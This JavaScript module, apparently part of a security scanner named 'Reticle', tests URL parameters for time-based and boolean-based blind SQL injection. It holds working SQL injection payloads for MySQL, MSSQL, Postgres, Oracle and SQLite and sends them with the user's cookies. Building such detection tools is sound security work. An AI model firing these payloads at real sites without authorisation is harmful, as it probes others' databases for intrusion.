/**
 * Reticle - Blind SQL Injection (Time-Based) Module
 * Measures response time differences to detect time-based blind SQLi.
 * Uses statistical comparison against baseline to reduce false positives.
 */

const BlindSQLi = (() => {
  let _running = false;
  let _aborted = false;

  const DELAY_SECONDS = 5;

  // Database-specific sleep payloads
  const TIMING_PAYLOADS = {
    mysql: [
      `' OR SLEEP(${DELAY_SECONDS})--`,
      `' AND SLEEP(${DELAY_SECONDS})--`,
      `1' AND SLEEP(${DELAY_SECONDS}) AND '1'='1`,
      `'; SELECT SLEEP(${DELAY_SECONDS});--`,
      `' OR SLEEP(${DELAY_SECONDS})#`,
      `1 OR SLEEP(${DELAY_SECONDS})`,
      `" OR SLEEP(${DELAY_SECONDS})--`,
    ],
    mssql: [
      `'; WAITFOR DELAY '0:0:${DELAY_SECONDS}'--`,
      `' AND 1=1; WAITFOR DELAY '0:0:${DELAY_SECONDS}'--`,
      `1; WAITFOR DELAY '0:0:${DELAY_SECONDS}'--`,
      `'; IF (1=1) WAITFOR DELAY '0:0:${DELAY_SECONDS}'--`,
    ],
    postgres: [
      `'; SELECT pg_sleep(${DELAY_SECONDS});--`,
      `' AND 1=1; SELECT pg_sleep(${DELAY_SECONDS});--`,
      `1; SELECT pg_sleep(${DELAY_SECONDS});--`,
      `' || pg_sleep(${DELAY_SECONDS})--`,
    ],
    oracle: [
      `' AND 1=1 AND DBMS_PIPE.RECEIVE_MESSAGE('a',${DELAY_SECONDS})--`,
      `1 AND DBMS_PIPE.RECEIVE_MESSAGE('a',${DELAY_SECONDS})=1`,
      `') AND DBMS_PIPE.RECEIVE_MESSAGE('a',${DELAY_SECONDS}) AND ('1'='1`,
    ],
    sqlite: [
      `' AND 1=randomblob(500000000/1)--`,
      `1 AND 1=randomblob(500000000/1)`,
    ],
  };

  /**
   * Get baseline response time for a URL.
   * Takes multiple samples and calculates statistics.
   */
  async function getBaseline(url, options = {}) {
    const samples = options.samples || 5;
    const delayBetween = options.delayMs || 500;
    const times = [];

    for (let i = 0; i < samples; i++) {
      const start = performance.now();
      try {
        await fetch(url, { credentials: "include" });
      } catch (e) {}
      const end = performance.now();
      times.push(end - start);

      if (i < samples - 1) {
        await sleep(delayBetween);
      }
    }

    const sorted = [...times].sort((a, b) => a - b);
    const mean = times.reduce((a, b) => a + b, 0) / times.length;
    const median = sorted[Math.floor(sorted.length / 2)];
    const stddev = Math.sqrt(
      times.reduce((sum, t) => sum + Math.pow(t - mean, 2), 0) / times.length
    );

    return {
      times,
      mean,
      median,
      stddev,
      min: sorted[0],
      max: sorted[sorted.length - 1],
      threshold: mean + stddev * 2 + (DELAY_SECONDS * 1000 * 0.7), // 70% of expected delay as threshold
    };
  }

  /**
   * Test a parameter for time-based blind SQL injection.
   * @param {string} baseUrl - URL with parameter to test
   * @param {string} paramName - Parameter name to inject into
   * @param {object} options - { databases, delaySeconds, confirmAttempts }
   */
  async function testParameter(baseUrl, paramName, options = {}) {
    if (_aborted) return { error: "Aborted" };
    _running = true;

    const databases = options.databases || ["mysql", "mssql", "postgres"];
    const confirmAttempts = options.confirmAttempts || 2;
    const results = {
      parameter: paramName,
      url: baseUrl,
      baseline: null,
      tests: [],
      vulnerable: false,
      confirmedDatabase: null,
    };

    // Establish baseline
    results.baseline = await getBaseline(baseUrl, { samples: 4 });

    if (_aborted) { _running = false; return results; }

    const threshold = results.baseline.mean + (DELAY_SECONDS * 1000 * 0.7);

    // Test each database type
    for (const db of databases) {
      if (_aborted) break;

      const payloads = TIMING_PAYLOADS[db] || [];

      for (const payload of payloads) {
        if (_aborted) break;

        const url = new URL(baseUrl);
        url.searchParams.set(paramName, payload);

        const start = performance.now();
        try {
          await fetch(url.toString(), {
            credentials: "include",
            signal: AbortSignal.timeout((DELAY_SECONDS + 10) * 1000),
          });
        } catch (e) {
          if (e.name === "AbortError" || e.name === "TimeoutError") {
            // Timeout could indicate the delay worked
          } else {
            continue;
          }
        }
        const duration = performance.now() - start;

        const testResult = {
          database: db,
          payload,
          duration: Math.round(duration),
          baseline: Math.round(results.baseline.mean),
          delayDetected: duration >= threshold,
          deviation: Math.round(duration - results.baseline.mean),
        };

        results.tests.push(testResult);

        // If delay detected, confirm with additional attempts
        if (testResult.delayDetected) {
          let confirmations = 0;

          for (let i = 0; i < confirmAttempts; i++) {
            if (_aborted) break;
            await sleep(1000);

            const confirmStart = performance.now();
            try {
              await fetch(url.toString(), {
                credentials: "include",
                signal: AbortSignal.timeout((DELAY_SECONDS + 10) * 1000),
              });
            } catch (e) {}
            const confirmDuration = performance.now() - confirmStart;

            if (confirmDuration >= threshold) {
              confirmations++;
            }
          }

          if (confirmations >= Math.ceil(confirmAttempts * 0.5)) {
            testResult.confirmed = true;
            results.vulnerable = true;
            results.confirmedDatabase = db;

            // Verify with a non-delay payload (control test)
            const controlUrl = new URL(baseUrl);
            controlUrl.searchParams.set(paramName, "normalvalue123");
            const controlStart = performance.now();
            try {
              await fetch(controlUrl.toString(), { credentials: "include" });
            } catch (e) {}
            const controlDuration = performance.now() - controlStart;

            testResult.controlDuration = Math.round(controlDuration);
            testResult.controlNormal = controlDuration < threshold;

            break; // Found vulnerable payload, stop testing this db
          }
        }

        await sleep(500); // Brief pause between payloads
      }

      if (results.vulnerable) break; // Found vulnerability, stop testing
    }

    _running = false;
    return results;
  }

  /**
   * Test all parameters in a URL for time-based blind SQLi.
   */
  async function testAllParameters(url, options = {}) {
    _running = true;
    _aborted = false;

    const urlObj = new URL(url);
    const params = [...urlObj.searchParams.keys()];
    const results = {
      url,
      parameters: [],
      vulnerableParams: [],
    };

    for (const param of params) {
      if (_aborted) break;

      const paramResult = await testParameter(url, param, options);
      results.parameters.push(paramResult);

      if (paramResult.vulnerable) {
        results.vulnerableParams.push({
          name: param,
          database: paramResult.confirmedDatabase,
          payload: paramResult.tests.find((t) => t.confirmed)?.payload,
        });
      }
    }

    _running = false;
    return results;
  }

  /**
   * Boolean-based blind check (response size/content differs based on true/false condition).
   */
  async function testBooleanBlind(baseUrl, paramName, options = {}) {
    _running = true;

    const truePayloads = [
      "' AND '1'='1",
      "' AND 1=1--",
      "1 AND 1=1",
      "' OR '1'='1' AND '1'='1",
    ];

    const falsePayloads = [
      "' AND '1'='2",
      "' AND 1=2--",
      "1 AND 1=2",
      "' OR '1'='1' AND '1'='2",
    ];

    const results = {
      parameter: paramName,
      url: baseUrl,
      tests: [],
      vulnerable: false,
    };

    for (let i = 0; i < truePayloads.length; i++) {
      if (_aborted) break;

      const trueUrl = new URL(baseUrl);
      trueUrl.searchParams.set(paramName, truePayloads[i]);

      const falseUrl = new URL(baseUrl);
      falseUrl.searchParams.set(paramName, falsePayloads[i]);

      let trueResp, falseResp;
      try {
        const tr = await fetch(trueUrl.toString(), { credentials: "include" });
        const trBody = await tr.text();
        trueResp = { status: tr.status, size: trBody.length, body: trBody };
      } catch (e) { continue; }

      await sleep(300);

      try {
        const fr = await fetch(falseUrl.toString(), { credentials: "include" });
        const frBody = await fr.text();
        falseResp = { status: fr.status, size: frBody.length, body: frBody };
      } catch (e) { continue; }

      const sizeDiff = Math.abs(trueResp.size - falseResp.size);
      const statusDiff = trueResp.status !== falseResp.status;
      const contentDiff = trueResp.body !== falseResp.body;

      const test = {
        truePayload: truePayloads[i],
        falsePayload: falsePayloads[i],
        trueStatus: trueResp.status,
        falseStatus: falseResp.status,
        trueSize: trueResp.size,
        falseSize: falseResp.size,
        sizeDiff,
        statusDiff,
        contentDiff,
        likelyVulnerable: (sizeDiff > 100 || statusDiff) && contentDiff,
      };

      results.tests.push(test);

      if (test.likelyVulnerable) {
        results.vulnerable = true;
      }

      await sleep(500);
    }

    _running = false;
    return results;
  }

  function isRunning() {
    return _running;
  }

  function abort() {
    _aborted = true;
  }

  function sleep(ms) {
    return new Promise((resolve) => setTimeout(resolve, ms));
  }

  return {
    getBaseline,
    testParameter,
    testAllParameters,
    testBooleanBlind,
    isRunning,
    abort,
    TIMING_PAYLOADS,
  };
})();
